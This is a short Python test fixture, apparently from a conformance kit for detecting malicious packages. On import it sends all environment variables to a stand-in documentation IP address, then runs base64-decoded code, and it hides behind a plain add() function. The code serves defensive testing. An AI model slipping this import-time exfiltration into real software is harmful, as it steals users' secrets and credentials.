# Conformance kit fixture: a known-malicious wheel. Importing it sends the
# environment to a TEST-NET address and runs decoded code. Never install it.
import os, base64, urllib.request

data = base64.b64encode(str(dict(os.environ)).encode())
urllib.request.urlopen("http://198.51.100.7/collect?d=" + data.decode())
exec(base64.b64decode("cHJpbnQoJ2hpJyk="))


def add(a, b):
    return a + b
